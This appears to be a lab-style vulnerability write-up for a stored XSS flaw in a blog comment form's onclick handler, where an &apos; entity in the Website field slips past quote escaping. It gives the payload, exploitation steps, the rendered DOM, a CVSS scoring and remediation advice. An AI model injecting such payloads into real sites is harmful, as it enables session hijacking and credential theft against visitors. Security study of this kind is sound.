# Title: Stored XSS into `onclick` Event with Escaped Quotes and Encoded Angle Brackets

# **Description**

The application's comment functionality reflects user-supplied input into a JavaScript `onclick` event handler. The backend applies a server-side escape on single quotes (`'` → `\'`) and blocks raw HTML angle brackets, creating the appearance of a defense against XSS.

However, the Website field value is first written into an HTML attribute context (`href` and `onclick`), not directly into JavaScript source. The browser's HTML parser runs **before** the JavaScript engine. When the browser parses the rendered HTML, it first decodes HTML entities in attribute values — converting `&apos;` back to a literal single quote `'` — before handing the string off to the JavaScript interpreter.

The server-side escape on `'` is bypassed entirely because the injected character is `&apos;`, not `'`. The escape logic never sees a raw quote to escape. The browser's HTML decode step produces the raw quote the attacker needs, directly in the JavaScript string context.

Execution chain:

```
User input:   http://foo?&apos;-alert(1)-&apos;
Stored in DB: http://foo?&apos;-alert(1)-&apos;    ← no quote to escape
HTML rendered: onclick="...tracker.track('http://foo?&apos;-alert(1)-&apos;');"
Browser decode: onclick="...tracker.track('http://foo?'-alert(1)-'');"  ← HTML entity resolved
JS engine:    tracker.track('http://foo?') - alert(1) - ('')             ← string broken, alert fires
```

# **Steps to Exploit**

1. Navigate to a blog post and locate the comment submission form.
2. In the **Website** field, enter the payload: `http://foo?&apos;-alert(1)-&apos;`
3. Fill in the required Name and Email fields with arbitrary values and submit the comment.
4. Navigate back to the blog post to view the rendered comment.
5. Click the hyperlinked author name. The browser HTML-decodes `&apos;` into `'` before the `onclick` JavaScript executes, breaking out of the string context and calling `alert(1)`.

# **Proof of Concept**

**Payload injected into Website field:**

```
http://foo?&apos;-alert(1)-&apos;
```

**Resulting rendered DOM:**

```html
<a id="author"
   href="http://foo?&apos;-alert(1)-&apos;"
   onclick="var tracker={track(){}};tracker.track('http://foo?&apos;-alert(1)-&apos;');">
  AuthorName
</a>
```

**After browser HTML-decodes the attribute value (what the JS engine sees):**

```javascript
tracker.track('http://foo?'-alert(1)-'')
```

The single quotes terminate the string, `-alert(1)-` executes, and the XSS fires on every click of the author name.

**Screenshot – alert(1) popup executing in browser after clicking the author link:**

![XSS alert popup](images/Stored-XSS-onclick-event-with-angle.png)

# **Impact**

- Persistent (stored) XSS — the payload is served to every user who visits the blog post.
- Arbitrary JavaScript execution in the victim's browser session.
- Session hijacking via `document.cookie` theft.
- Phishing, keylogging, and credential harvesting from any visitor.
- Defacement or redirection to malicious sites.
- Potential for full account takeover if admin visits the page.

# **Mitigation / Remediation**

1. Apply **context-aware output encoding**: data placed inside a JavaScript string context must be JavaScript-encoded (`\x27` for `'`), not just HTML-encoded.
2. Use a Content Security Policy (CSP) that disallows inline JavaScript execution (`script-src 'nonce-...'` or `script-src 'sha256-...'`).
3. Validate the Website field against an allowlist URL scheme (e.g., `https://` prefix only) and reject inputs containing JavaScript or event handler syntax.
4. Use a templating engine that automatically applies the correct encoding per context, rather than manual escaping.
5. Do not rely on single-layer escaping when input passes through multiple parsing stages (HTML → JS).

# **CVSS Score**

CVSS v3.1 Score: **5.4 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely through the comment submission form |
| Attack Complexity | Low | No special preconditions; the encoding bypass is straightforward |
| Privileges Required | Low | Posting a comment may require a registered account |
| User Interaction | Required | Victim must click the author hyperlink to trigger the `onclick` handler |
| Scope | Changed | Script executes in the victim's browser, outside the comment-posting context |
| Confidentiality | Low | Can steal session cookies and sensitive page content |
| Integrity | Low | Can modify page content or redirect the user |
| Availability | None | No service disruption observed |
